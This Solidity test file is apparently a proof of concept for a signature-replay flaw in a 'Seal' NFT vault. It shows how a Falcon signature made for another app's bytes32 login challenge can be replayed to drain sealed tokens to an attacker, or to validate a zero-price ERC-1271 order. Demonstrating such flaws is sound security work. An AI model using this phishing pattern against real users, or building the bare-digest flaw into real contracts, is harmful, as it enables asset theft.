// SPDX-License-Identifier: MIT
pragma solidity 0.8.36;

import {IERC1271} from "@openzeppelin/contracts/interfaces/IERC1271.sol";
import {Base} from "../Base.t.sol";
import {Seal} from "../../src/seal/Seal.sol";
import {VerifierRegistry} from "../../src/seal/VerifierRegistry.sol";

/// Stand-in for "some other app that uses a Falcon key": an ERC-7913-style account / sign-in
/// service that checks Falcon signatures over a bare bytes32 hash (the shape ERC-7913 verifiers
/// and hash-signing smart accounts use). It is honest; it just signs 32-byte hashes.
contract OtherFalconApp {
    VerifierRegistry immutable registry;
    bytes32 immutable keyHash;

    constructor(VerifierRegistry r, bytes memory pk) {
        registry = r;
        keyHash = keccak256(pk);
    }

    /// "Sign in with your Falcon key": the server hands out a 32-byte challenge.
    function checkLogin(bytes32 challenge, bytes calldata pk, bytes calldata sig) external view returns (bool) {
        return keccak256(pk) == keyHash && registry.verify(1, pk, abi.encodePacked(challenge), sig);
    }
}

/// CLAIM: every Seal / factory message is abi.encodePacked(bytes32 digest), i.e. exactly the shape
/// of "a raw 32-byte hash". A Falcon signature produced by any tool that signs bytes32 hashes is
/// therefore interchangeable with a Seal execute / ERC-1271 authorization whenever the attacker
/// picks the hash. The test signs with the test-only mock, standing in for the victim's signer.
contract BareDigestSigningPhishingPoC is Base {
    Seal seal;
    OtherFalconApp app;
    address attacker = makeAddr("attacker");

    function setUp() public override {
        super.setUp();
        seal = _aliceSeal();
        _mint(address(seal), 3); // Boys 1..3, sealed
        app = new OtherFalconApp(registry, alicePk); // alice reuses her Falcon key in another app
    }

    function test_rawHashLoginSignature_drainsSeal() public {
        for (uint256 id = 1; id <= 3; ++id) {
            assertTrue(boys.isSealed(id));
        }

        // 1) Attacker builds the drain and uses its executeDigest as the "login challenge".
        Seal.Call[] memory calls = new Seal.Call[](3);
        for (uint256 i; i < 3; ++i) {
            calls[i] = Seal.Call(
                address(boys), 0, abi.encodeWithSignature("transferFrom(address,address,uint256)", address(seal), attacker, i + 1)
            );
        }
        uint256 deadline = vm.getBlockTimestamp() + 1 hours;
        bytes32 challenge = seal.executeDigest(calls, deadline, 0, seal.nonce());

        // 2) Victim's Falcon tool signs the 32-byte challenge for the other app.
        bytes memory loginSig = falcon.sign(alicePk, abi.encodePacked(challenge));
        assertTrue(app.checkLogin(challenge, alicePk, loginSig), "a genuine sign-in signature for the other app");

        // The contracts cannot tell it apart from a real Seal execute signature: byte-identical.
        assertEq(keccak256(loginSig), keccak256(_signExec(seal, alicePk, calls, deadline, 0)));

        // 3) Attacker replays it as a Seal action.
        vm.prank(attacker);
        seal.execute(calls, deadline, 0, alicePk, loginSig);

        // Bad outcome: every Boy left the Seal "with a valid post-quantum signature".
        for (uint256 id = 1; id <= 3; ++id) {
            assertEq(boys.ownerOf(id), attacker);
            assertFalse(boys.isSealed(id));
        }
    }

    function test_rawHashLoginSignature_isValidSeal1271Order() public view {
        // A marketplace order selling the Seal's Boys for nothing (opaque hash to the victim).
        bytes32 orderHash = keccak256("seaport: sell Boys #1-#3 from the Seal for 0 ETH");
        bytes32 challenge = seal.erc1271Digest(orderHash);

        bytes memory loginSig = falcon.sign(alicePk, abi.encodePacked(challenge));
        assertTrue(app.checkLogin(challenge, alicePk, loginSig));

        // The Seal vouches for the order.
        assertEq(seal.isValidSignature(orderHash, abi.encode(alicePk, loginSig)), IERC1271.isValidSignature.selector);
    }
}
